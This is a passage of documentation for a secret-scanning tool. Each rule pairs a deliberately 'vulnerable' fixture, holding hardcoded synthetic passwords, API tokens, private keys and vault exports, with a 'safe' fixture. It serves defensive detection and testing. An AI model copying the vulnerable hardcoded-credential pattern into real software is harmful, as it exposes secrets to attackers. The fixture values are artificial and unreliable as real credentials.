**Vulnerable example** ([`src/lib/rules/fixtures/fw-config-appsettings.vulnerable.json`](../src/lib/rules/fixtures/fw-config-appsettings.vulnerable.json)):

```json
{
  "ConnectionStrings": {
    "DefaultConnection": "Host=pg.internal.example.com;Port=5432;Database=billing;Username=billing_app;Password=AppSettingsPgSecret9Q7wR5t"
  },
  "Jwt": {
    "Issuer": "https://auth.example.com",
    "SigningKey": "jwt-signing-secret-9Q7wR5tY3uI1oP8aS6dF4gH2jK"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/fw-config-appsettings.safe.json`](../src/lib/rules/fixtures/fw-config-appsettings.safe.json)):

```json
{
  "ConnectionStrings": {
    "DefaultConnection": "Server=(localdb)\\mssqllocaldb;Database=Billing;Trusted_Connection=True;",
    "Externalized": "Host=pg.internal;Database=billing;Username=app;Password=${DB_PASSWORD}"
  },
  "Jwt": {
    "Issuer": "https://auth.example.com",
    "SigningKey": "${JWT_SIGNING_KEY}"
  }
}
```

### SEC_SOCIAL_FACEBOOK_APP_SECRET

**Exposed Facebook App Secret**

Detects hardcoded Facebook App Secrets (`FACEBOOK_APP_SECRET`, `FB_APP_SECRET`) while skipping public `FACEBOOK_APP_ID` identifiers.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SOCIAL_FACEBOOK_APP_SECRET"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/social-facebook.vulnerable.env`](../src/lib/rules/fixtures/social-facebook.vulnerable.env)):

```dotenv
FACEBOOK_APP_ID=1234567890123456
FACEBOOK_APP_SECRET=9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d
```

**Safe example** ([`src/lib/rules/fixtures/social-facebook.safe.env`](../src/lib/rules/fixtures/social-facebook.safe.env)):

```dotenv
NEXT_PUBLIC_FACEBOOK_APP_ID=1234567890123456
FACEBOOK_APP_ID=1234567890123456
FACEBOOK_APP_SECRET=${FACEBOOK_APP_SECRET}
FB_APP_SECRET=YOUR_FACEBOOK_APP_SECRET
```

### SEC_FRAMEWORK_DJANGO_SECRET_KEY

**Hardcoded Django SECRET_KEY**

Detects hardcoded Django `SECRET_KEY` literals while ignoring environment lookups (`os.environ`, `os.getenv`) and documented placeholder strings, and explains session/cookie rotation impact.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python (Django settings.py), dotenv (.env)
- **Disable:** `disabledRules: ["SEC_FRAMEWORK_DJANGO_SECRET_KEY"]` (family flag: `frameworkSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/framework-django.vulnerable.py`](../src/lib/rules/fixtures/framework-django.vulnerable.py)):

```python
# Django production settings sample
ALLOWED_HOSTS = ["app.example.com"]
SECRET_KEY = "django-insecure-9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1eR8tY6uI4o"
```

**Safe example** ([`src/lib/rules/fixtures/framework-django.safe.py`](../src/lib/rules/fixtures/framework-django.safe.py)):

```python
import os

ALLOWED_HOSTS = ["app.example.com"]
SECRET_KEY = os.environ["DJANGO_SECRET_KEY"]
DEBUG = False
```

### SEC_FRAMEWORK_RAILS_SECRET

**Exposed Ruby on Rails master.key or secret_key_base**

Detects committed Rails `master.key`, `credentials/*.key`, `RAILS_MASTER_KEY`, and hardcoded `secret_key_base` values while ignoring `&lt;%= ENV[...] %&gt;` lookups, and documents cookie/credential rotation impact.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Ruby (Rails), YAML (config/secrets.yml), Rails master.key
- **Disable:** `disabledRules: ["SEC_FRAMEWORK_RAILS_SECRET"]` (family flag: `frameworkSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/framework-rails-secrets.vulnerable.yml`](../src/lib/rules/fixtures/framework-rails-secrets.vulnerable.yml)):

```yaml
production:
  secret_key_base: 9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b
```

**Safe example** ([`src/lib/rules/fixtures/framework-rails-secrets.safe.yml`](../src/lib/rules/fixtures/framework-rails-secrets.safe.yml)):

```yaml
production:
  secret_key_base: <%= ENV["SECRET_KEY_BASE"] %>
```

### SEC_FRAMEWORK_LARAVEL_APP_KEY

**Hardcoded Laravel APP_KEY**

Detects hardcoded Laravel `APP_KEY` encryption keys while ignoring `env('APP_KEY')` and documented placeholders (`SomeRandomString`), and explains encrypted payload/session rotation impact.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** PHP (Laravel config/app.php), dotenv (.env)
- **Disable:** `disabledRules: ["SEC_FRAMEWORK_LARAVEL_APP_KEY"]` (family flag: `frameworkSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/framework-laravel.vulnerable.env`](../src/lib/rules/fixtures/framework-laravel.vulnerable.env)):

```dotenv
APP_NAME=AcmeBilling
APP_KEY=base64:9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1e=
```

**Safe example** ([`src/lib/rules/fixtures/framework-laravel.safe.env`](../src/lib/rules/fixtures/framework-laravel.safe.env)):

```dotenv
APP_NAME=AcmeBilling
APP_KEY=${APP_KEY}
APP_DEBUG=false
```

### SEC_APPLE_P8_PRIVATE_KEY

**Exposed Apple APNs / App Store Connect .p8 Private Key**

Detects committed Apple `.p8` PKCS#8 private keys with App Store Connect or APNs context, reporting the file kind and revocation page while masking private key material.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** PKCS#8 PEM (.p8)
- **Disable:** `disabledRules: ["SEC_APPLE_P8_PRIVATE_KEY"]` (family flag: `credentialFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/apple-apns-AuthKey_9X8Y7Z6W5V.vulnerable.p8`](../src/lib/rules/fixtures/apple-apns-AuthKey_9X8Y7Z6W5V.vulnerable.p8)):

```text
-----BEGIN PRIVATE KEY-----
MIGTAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBHkwdwIBAQQg9Q7wR5tY3uI1oP8a
S6dF4gH2jK0lZ9xC7vB5nM3qW1egCgYIKoZIzj0DAQehRANCAATrKp9mQ2rT4vX8
zL1cD5fH3jW6yN0sA9eR4uG7iO2pK5mQ8wZ1xC3vB6nM9tY4qW1eR8tY6uI4oP2a
-----END PRIVATE KEY-----
```

**Safe example** ([`src/lib/rules/fixtures/apple-apns-AuthKey_SAMPLE0001.safe.p8`](../src/lib/rules/fixtures/apple-apns-AuthKey_SAMPLE0001.safe.p8)):

```text
-----BEGIN PRIVATE KEY-----
TRUNCATED_PLACEHOLDER_NOT_A_VALID_KEY
```

### SEC_GOOGLE_OAUTH_CLIENT_SECRET_FILE

**Exposed Google OAuth Client Secret JSON File**

Detects Google OAuth 2.0 `installed` / `web` client secret JSON structures regardless of filename while masking secrets and ignoring placeholder values.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** JSON (Google OAuth client_secret*.json)
- **Disable:** `disabledRules: ["SEC_GOOGLE_OAUTH_CLIENT_SECRET_FILE"]` (family flag: `credentialFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/google-client-secret.vulnerable.json`](../src/lib/rules/fixtures/google-client-secret.vulnerable.json)):

```json
{
  "installed": {
    "client_id": "123456789012-abc123def456.apps.googleusercontent.com",
    "project_id": "acme-desktop-sync",
    "auth_uri": "https://accounts.google.com/o/oauth2/auth",
    "token_uri": "https://oauth2.googleapis.com/token",
    "client_secret": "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Z",
    "redirect_uris": ["http://localhost"]
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/google-client-secret.safe.json`](../src/lib/rules/fixtures/google-client-secret.safe.json)):

```json
{
  "web": {
    "client_id": "123456789012-abc123def456.apps.googleusercontent.com",
    "project_id": "acme-web-portal",
    "auth_uri": "https://accounts.google.com/o/oauth2/auth",
    "token_uri": "https://oauth2.googleapis.com/token",
    "client_secret": "YOUR_GOOGLE_CLIENT_SECRET",
    "redirect_uris": ["https://app.example.com/callback"]
  }
}
```

### SEC_BITWARDEN_VAULT_EXPORT

**Committed Bitwarden JSON or CSV Vault Export**

Detects encrypted and unencrypted Bitwarden JSON and CSV vault exports by schema structure and column headers regardless of filename, ignoring empty exports and allowlisted samples.

- **CWE:** `CWE-312`
- **Severity:** `CRITICAL`
- **Languages:** Bitwarden (*.json, *.csv)
- **Disable:** `disabledRules: ["SEC_BITWARDEN_VAULT_EXPORT"]` (family flag: `passwordManagerRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/password-manager-bitwarden.vulnerable.json`](../src/lib/rules/fixtures/password-manager-bitwarden.vulnerable.json)):

```json
{
  "encrypted": false,
  "folders": [{ "id": "f1", "name": "Work" }],
  "items": [
    {
      "id": "item-1",
      "organizationId": null,
      "folderId": "f1",
      "type": 1,
      "name": "Production AWS Console",
      "login": {
        "uris": [{ "match": null, "uri": "https://console.aws.amazon.com" }],
        "username": "root-ops@acme.internal",
        "password": "Bitwarden_ProdSecret_7xP4nQ9vM2"
      }
    }
  ]
}
```

**Safe example** ([`src/lib/rules/fixtures/password-manager.safe.json`](../src/lib/rules/fixtures/password-manager.safe.json)):

```json
{
  "encrypted": false,
  "folders": [],
  "items": []
}
```

### SEC_FW_CONFIG_SPRING_PROPERTIES

**Hardcoded Credentials in Spring application.properties or application.yml**

Parses Spring `application.properties` and nested `application*.yml` configs for literal datasource, mail, OAuth2 client-secret, and JWT secrets while ignoring `${...}` env placeholders.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Java Properties (application.properties), YAML (application.yml)
- **Disable:** `disabledRules: ["SEC_FW_CONFIG_SPRING_PROPERTIES"]` (family flag: `frameworkConfigRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/fw-config-application-yaml.vulnerable.yml`](../src/lib/rules/fixtures/fw-config-application-yaml.vulnerable.yml)):

```yaml
spring:
  datasource:
    url: jdbc:mysql://mysql.internal.example.com:3306/payments
    username: payments_svc
    password: SpringYamlDbSecret9Q7wR5t
  security:
    oauth2:
      client:
        registration:
          github:
            client-id: Iv1.publicClientId1234
            client-secret: YamlOAuthClientSecret9Q7wR5tY3uI1oP
```

**Safe example** ([`src/lib/rules/fixtures/fw-config-application-yaml.safe.yml`](../src/lib/rules/fixtures/fw-config-application-yaml.safe.yml)):

```yaml
spring:
  datasource:
    url: jdbc:mysql://mysql.internal.example.com:3306/payments
    username: ${DB_USER:payments_svc}
    password: ${DB_PASSWORD}
  security:
    oauth2:
      client:
        registration:
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
```

### SEC_DNS_CLOUDFLARE_TOKEN

**Exposed Cloudflare API Token or Global Key**

Detects Cloudflare API Tokens (`CLOUDFLARE_API_TOKEN`, `CF_API_TOKEN`, Bearer) and Global API Keys (`CLOUDFLARE_API_KEY`, `X-Auth-Key`) while skipping non-secret Zone/Account IDs and emails.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py, .yaml)
- **Disable:** `disabledRules: ["SEC_DNS_CLOUDFLARE_TOKEN"]` (family flag: `dnsCdnRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dns-cloudflare.vulnerable.env`](../src/lib/rules/fixtures/dns-cloudflare.vulnerable.env)):

```dotenv
CLOUDFLARE_API_TOKEN=cf_tok_9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3q
CLOUDFLARE_API_KEY=9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1
```

**Safe example** ([`src/lib/rules/fixtures/dns-cloudflare.safe.env`](../src/lib/rules/fixtures/dns-cloudflare.safe.env)):

```dotenv
CLOUDFLARE_ZONE_ID=023e105f4ecef8ad9ca31a8372d0c353
CLOUDFLARE_ACCOUNT_ID=f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6
CLOUDFLARE_EMAIL=ops@example.com
CLOUDFLARE_API_TOKEN=${CLOUDFLARE_API_TOKEN}
CLOUDFLARE_API_KEY=YOUR_CLOUDFLARE_GLOBAL_KEY
```

### SEC_SOCIAL_X_API_CREDENTIALS

**Exposed X (Twitter) API Secret or Bearer Token**

Detects X (Twitter) API/Consumer secrets and OAuth 2.0 Bearer Tokens (`TWITTER_BEARER_TOKEN`, `AAAAA...`) while ignoring public `CLIENT_ID` values.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SOCIAL_X_API_CREDENTIALS"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/social-x.vulnerable.env`](../src/lib/rules/fixtures/social-x.vulnerable.env)):

```dotenv
TWITTER_CONSUMER_KEY=AbCdEfGhIjKlMnOpQrStUvWxYz
TWITTER_CONSUMER_SECRET=9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3q
TWITTER_BEARER_TOKEN=AAAAAAAAAAAAAAAAAAAAANRILgAAAAAAnNwIzUejRCOuH5E6I8xnZz4puTs%3D9Q7wR5tY3uI1oP8aS6dF
```

**Safe example** ([`src/lib/rules/fixtures/social-x.safe.env`](../src/lib/rules/fixtures/social-x.safe.env)):

```dotenv
X_CLIENT_ID=public_oauth2_client_id_123456
TWITTER_CLIENT_ID=public_twitter_client_id_789012
TWITTER_BEARER_TOKEN=${TWITTER_BEARER_TOKEN}
TWITTER_CONSUMER_SECRET=placeholder_twitter_consumer_secret
```

### SEC_SOCIAL_LINKEDIN_CLIENT_SECRET

**Exposed LinkedIn OAuth Client Secret**

Detects hardcoded LinkedIn OAuth Client Secrets (`LINKEDIN_CLIENT_SECRET`) while ignoring public `LINKEDIN_CLIENT_ID` values.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SOCIAL_LINKEDIN_CLIENT_SECRET"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/social-linkedin.vulnerable.env`](../src/lib/rules/fixtures/social-linkedin.vulnerable.env)):

```dotenv
LINKEDIN_CLIENT_ID=78abc123def456
LINKEDIN_CLIENT_SECRET=lnSec9Q7wR5tY3uI1oP8a
```

**Safe example** ([`src/lib/rules/fixtures/social-linkedin.safe.env`](../src/lib/rules/fixtures/social-linkedin.safe.env)):

```dotenv
LINKEDIN_CLIENT_ID=78abc123def456
LINKEDIN_CLIENT_SECRET=${LINKEDIN_CLIENT_SECRET}
LINKEDIN_REDIRECT_URI=https://app.example.com/auth/linkedin/callback
```

### SEC_GAMING_TWITCH_CLIENT_SECRET

**Exposed Twitch OAuth Client Secret**

Detects hardcoded Twitch Client Secrets and OAuth chat tokens (`TWITCH_CLIENT_SECRET`, `oauth:...`) while skipping public `TWITCH_CLIENT_ID` values.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_GAMING_TWITCH_CLIENT_SECRET"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/gaming-twitch.vulnerable.env`](../src/lib/rules/fixtures/gaming-twitch.vulnerable.env)):

```dotenv
TWITCH_CLIENT_ID=gp762nuuoqcoxypju8c569th9ao7q5
TWITCH_CLIENT_SECRET=tw7q9wR5tY3uI1oP8aS6dF4gH2jK0l
```

**Safe example** ([`src/lib/rules/fixtures/gaming-twitch.safe.env`](../src/lib/rules/fixtures/gaming-twitch.safe.env)):

```dotenv
NEXT_PUBLIC_TWITCH_CLIENT_ID=gp762nuuoqcoxypju8c569th9ao7q5
TWITCH_CLIENT_ID=gp762nuuoqcoxypju8c569th9ao7q5
TWITCH_CLIENT_SECRET=YOUR_TWITCH_CLIENT_SECRET
```

### SEC_GAMING_STEAM_API_KEY

**Exposed Steam Web API Key**

Detects Steam Web API keys (`STEAM_API_KEY`, `?key=...` on Steam endpoints) while ignoring public `STEAM_APP_ID` and `STEAM_ID` fields.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_GAMING_STEAM_API_KEY"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/gaming-steam.vulnerable.env`](../src/lib/rules/fixtures/gaming-steam.vulnerable.env)):

```dotenv
STEAM_APP_ID=730
STEAM_API_KEY=9A8B7C6D5E4F3A2B1C0D9E8F7A6B5C4D
```

**Safe example** ([`src/lib/rules/fixtures/gaming-steam.safe.env`](../src/lib/rules/fixtures/gaming-steam.safe.env)):

```dotenv
STEAM_APP_ID=730
STEAM_ID=76561198012345678
STEAM_API_KEY=${STEAM_API_KEY}
STEAM_WEB_API_KEY=placeholder_steam_web_api_key
```

### SEC_SOCIAL_DISCORD_CLIENT_SECRET

**Exposed Discord OAuth Client Secret**

Detects Discord OAuth2 Client Secrets (`DISCORD_CLIENT_SECRET`, `DISCORD_OAUTH_SECRET`) while skipping public `DISCORD_CLIENT_ID` / `DISCORD_APPLICATION_ID` values.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_SOCIAL_DISCORD_CLIENT_SECRET"]` (family flag: `socialGamingRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/social-discord.vulnerable.env`](../src/lib/rules/fixtures/social-discord.vulnerable.env)):

```dotenv
DISCORD_CLIENT_ID=112233445566778899
DISCORD_CLIENT_SECRET=dcSec9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ
```

**Safe example** ([`src/lib/rules/fixtures/social-discord.safe.env`](../src/lib/rules/fixtures/social-discord.safe.env)):

```dotenv
NEXT_PUBLIC_DISCORD_CLIENT_ID=112233445566778899
DISCORD_APPLICATION_ID=112233445566778899
DISCORD_CLIENT_SECRET=${DISCORD_CLIENT_SECRET}
DISCORD_REDIRECT_URI=https://app.example.com/auth/discord/callback
```

### SEC_DNS_GODADDY_KEY

**Exposed GoDaddy API Key or Secret**

Detects GoDaddy `sso-key` authorization headers and `GODADDY_API_KEY` / `GODADDY_API_SECRET` credentials while ignoring public Shopper IDs and domain names.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_DNS_GODADDY_KEY"]` (family flag: `dnsCdnRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dns-godaddy.vulnerable.ts`](../src/lib/rules/fixtures/dns-godaddy.vulnerable.ts)):

```typescript
export const godaddyHeaders = {
  Authorization: "sso-key gd9Q7wR5tY3uI1oP8aS6dF4g:gdSec3eR8tY6uI4oP2aS9dF7gH5jK",
  Accept: "application/json",
};
```

**Safe example** ([`src/lib/rules/fixtures/dns-godaddy.safe.ts`](../src/lib/rules/fixtures/dns-godaddy.safe.ts)):

```typescript
export const godaddyConfig = {
  endpoint: "https://api.godaddy.com/v1/domains",
  shopperId: "1234567890",
  apiKey: process.env.GODADDY_API_KEY ?? "YOUR_GODADDY_API_KEY",
  apiSecret: process.env.GODADDY_API_SECRET ?? "placeholder_godaddy_secret",
};
```

### SEC_DNS_NAMECHEAP_KEY

**Exposed Namecheap API Key**

Detects Namecheap API keys (`NAMECHEAP_API_KEY`, `&ApiKey=...`) with Namecheap context while skipping `NAMECHEAP_API_USER` and `ClientIp` fields.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_DNS_NAMECHEAP_KEY"]` (family flag: `dnsCdnRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dns-namecheap.vulnerable.env`](../src/lib/rules/fixtures/dns-namecheap.vulnerable.env)):

```dotenv
NAMECHEAP_API_USER=dnsadmin
NAMECHEAP_API_KEY=4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f
NAMECHEAP_CLIENT_IP=203.0.113.10
```

**Safe example** ([`src/lib/rules/fixtures/dns-namecheap.safe.env`](../src/lib/rules/fixtures/dns-namecheap.safe.env)):

```dotenv
NAMECHEAP_API_USER=dnsadmin
NAMECHEAP_CLIENT_IP=203.0.113.10
NAMECHEAP_API_KEY=${NAMECHEAP_API_KEY}
NAMECHEAP_SANDBOX_KEY=your_namecheap_sandbox_key_placeholder
```

### SEC_CDN_FASTLY_TOKEN

**Exposed Fastly API Token**

Detects Fastly API tokens (`FASTLY_API_TOKEN`, `Fastly-Key` header) while ignoring public `FASTLY_SERVICE_ID` and domains.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_CDN_FASTLY_TOKEN"]` (family flag: `dnsCdnRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cdn-fastly.vulnerable.env`](../src/lib/rules/fixtures/cdn-fastly.vulnerable.env)):

```dotenv
FASTLY_API_TOKEN=fSt9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC
FASTLY_SERVICE_ID=5v2K3m9P1q7R8t2W
```

**Safe example** ([`src/lib/rules/fixtures/cdn-fastly.safe.env`](../src/lib/rules/fixtures/cdn-fastly.safe.env)):

```dotenv
FASTLY_SERVICE_ID=5v2K3m9P1q7R8t2W4y6Z8a0C2e
FASTLY_API_TOKEN=${FASTLY_API_TOKEN}
FASTLY_DOMAIN=cdn.example.com
```

### SEC_CDN_AKAMAI_EDGEGRID

**Exposed Akamai EdgeGrid Credentials**

Detects Akamai EdgeGrid `client_secret`, `access_token`, and `client_token` (`akab-...`) in `.edgerc` files and code while skipping EdgeGrid `host` endpoints.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** .edgerc, All Languages & Env/Config Files (.env, .ts, .py)
- **Disable:** `disabledRules: ["SEC_CDN_AKAMAI_EDGEGRID"]` (family flag: `dnsCdnRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cdn-akamai-edgerc.vulnerable.edgerc`](../src/lib/rules/fixtures/cdn-akamai-edgerc.vulnerable.edgerc)):

```ini
[default]
host = akab-h2v3k4m5n6p7q8r9-1a2b3c4d5e6f7g8h.luna.akamaiapis.net
client_token = akab-9Q7wR5tY3uI1oP8a-S6dF4gH2jK0lZ9xC
client_secret = Qk9wR5tY3uI1oP8aS6dF4gH2jK0lZ9xC7vB5nM3qW1e=
access_token = akab-7P5kM3qW1eR8tY6u-I4oA2sD9fG1hJ3kL
```

**Safe example** ([`src/lib/rules/fixtures/cdn-akamai-edgerc.safe.edgerc`](../src/lib/rules/fixtures/cdn-akamai-edgerc.safe.edgerc)):

```ini
[default]
host = akab-h2v3k4m5n6p7q8r9-1a2b3c4d5e6f7g8h.luna.akamaiapis.net
client_token = YOUR_AKAMAI_CLIENT_TOKEN
client_secret = placeholder_akamai_client_secret
access_token = ${AKAMAI_ACCESS_TOKEN}
```

### SEC_BROKER_AMQP_CREDENTIALS

**AMQP / AMQPS URL With Embedded Password**

Detects `amqp://` and `amqps://` broker connection URLs containing embedded username/password credentials and masks the password in every output.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Languages & Env/Config Files (.env, .py, .ts, .js, .yaml)
- **Disable:** `disabledRules: ["SEC_BROKER_AMQP_CREDENTIALS"]` (family flag: `brokerSearchRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/broker-amqp.vulnerable.env`](../src/lib/rules/fixtures/broker-amqp.vulnerable.env)):

```dotenv
RABBITMQ_URL=amqps://queue_worker:RabbitMQProdSecret9Q7wR5t@mq.internal.example.com:5671/orders
CELERY_BROKER_URL=amqp://celery_user:CeleryQueueSecret8P2mN4@broker.internal.example.com:5672/
```

**Safe example** ([`src/lib/rules/fixtures/broker-amqp.safe.env`](../src/lib/rules/fixtures/broker-amqp.safe.env)):

```dotenv
RABBITMQ_URL=amqps://mq.internal.example.com:5671/orders
CELERY_BROKER_URL=amqp://celery_user:YOUR_AMQP_PASSWORD@localhost:5672/
AMQP_HOST=${RABBITMQ_URL}
```

### SEC_BROKER_NATS_CREDENTIALS

**NATS Credential File (.creds), NKey Seed, or Auth URL**

Detects NATS `.creds` user JWT/NKey seed files, private `SU...` NKey seeds, `nats://` credentialed URLs, and NATS auth tokens.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** NATS (.creds), All Languages & Env/Config Files
- **Disable:** `disabledRules: ["SEC_BROKER_NATS_CREDENTIALS"]` (family flag: `brokerSearchRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/broker-nats.vulnerable.creds`](../src/lib/rules/fixtures/broker-nats.vulnerable.creds)):

```text
-----BEGIN NATS USER JWT-----
eyJhbGciOiJlZDI1NTE5LW5rZXkiLCJ0eXAiOiJKV1QifQ.eyJqdGkiOiJOVzNKSzRRTUZKTFBSM1Q0VVY1V1g2WVoiLCJpc3MiOiJBQUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVoiLCJzdWIiOiJVQUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVoiLCJuYXRzIjp7InB1YiI6e30sInN1YiI6e30sInR5cGUiOiJ1c2VyIiwidmVyc2lvbiI6Mn19.signature_placeholder_base64
------END NATS USER JWT------

************************* IMPORTANT *************************
NKEY Seed printed below can be used to sign and prove identity.
NKEYs are sensitive and should be treated as secrets.

-----BEGIN USER NKEY SEED-----
SUAELX7M5Q2R3T4V6W7Y2Z3A5C7E2G4I6K7M2O3Q4S5U6W7Y2Z3A5C7E2G
------END USER NKEY SEED------
```

**Safe example** ([`src/lib/rules/fixtures/broker-nats.safe.env`](../src/lib/rules/fixtures/broker-nats.safe.env)):

```dotenv
NATS_URL=nats://localhost:4222
NATS_CREDS_FILE=/run/secrets/nats-client.creds
NATS_PUBLIC_USER_NKEY=UABCDEFGHJKLMNOPQRSTUVWXYZ234567234567234567234567234567
NATS_TOKEN=your_nats_token_placeholder
```

### SEC_AUTH_CLERK_SECRET_KEY

**Exposed Clerk Secret Key**

Detects hardcoded Clerk backend Secret Keys (`CLERK_SECRET_KEY`, `sk_live_*`, `sk_test_*`) while ignoring publishable browser keys (`pk_live_*`, `pk_test_*`).

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .ts, .js, .py)
- **Disable:** `disabledRules: ["SEC_AUTH_CLERK_SECRET_KEY"]` (family flag: `authCmsSecretRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/auth-cms-clerk.vulnerable.env`](../src/lib/rules/fixtures/auth-cms-clerk.vulnerable.env)):

```dotenv
CLERK_SECRET_KEY=sk_live_clerk_9Q7wR5tY3uI1oP8aS6dF4gH2jK0lZ
```

**Safe example** ([`src/lib/rules/fixtures/auth-cms-clerk.safe.env`](../src/lib/rules/fixtures/auth-cms-clerk.safe.env)):

```dotenv
NEXT_PUBLIC_CLERK_PUBLISHABLE_KEY=pk_live_Y2xlcmsucHVibGlzaGFibGUuZXhhbXBsZS5kZXYk
CLERK_SECRET_KEY=${CLERK_SECRET_KEY}
CLERK_SIGN_IN_URL=/sign-in
```

### SEC_EXCHANGE_BINANCE_CREDENTIALS

**Exposed Binance API Key or Secret**

Detects hardcoded Binance API keys and secrets via format and exchange context (`BINANCE_API_KEY`, `BINANCE_API_SECRET`, `@binance/connector`, `python-binance`, `ccxt.binance`). Flags key+secret pairs as `CRITICAL`, key-only matches as `MEDIUM`, masks values, and recommends IP allowlisting and withdrawal permission checks.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)
- **Disable:** `disabledRules: ["SEC_EXCHANGE_BINANCE_CREDENTIALS"]` (family flag: `cryptoExchangeRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/crypto-exchange-binance.vulnerable.env`](../src/lib/rules/fixtures/crypto-exchange-binance.vulnerable.env)):

```dotenv
BINANCE_API_KEY=bN7kP9mQ2rT4vX8zL1cD5fH3jW6yN0sA9eR4uG7iO2pK5mQ8wZ1xC3vB6nM9tY4q
BINANCE_API_SECRET=sR9tY4uI7oP2aS5dF8gH1jK4lZ7xC0vB3nM6qW9eR2tY5uI8oP1aS4dF7gH0jK3l
```

**Safe example** ([`src/lib/rules/fixtures/crypto-exchange-binance.safe.env`](../src/lib/rules/fixtures/crypto-exchange-binance.safe.env)):

```dotenv
BINANCE_API_KEY=YOUR_BINANCE_API_KEY
BINANCE_API_SECRET=${BINANCE_API_SECRET}
BINANCE_TESTNET_API_KEY=placeholder_binance_testnet_key
BINANCE_BASE_URL=https://api.binance.com
```

### SEC_FRAMEWORK_WORDPRESS_SALTS

**Hardcoded WordPress wp-config.php Auth Keys & Salts**

Detects hardcoded `AUTH_KEY`, `SECURE_AUTH_KEY`, `LOGGED_IN_KEY`, `NONCE_KEY`, and `*_SALT` constants in WordPress configs while ignoring `'put your unique phrase here'` and `getenv(...)` lookups.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** PHP (wp-config.php), dotenv (.env)
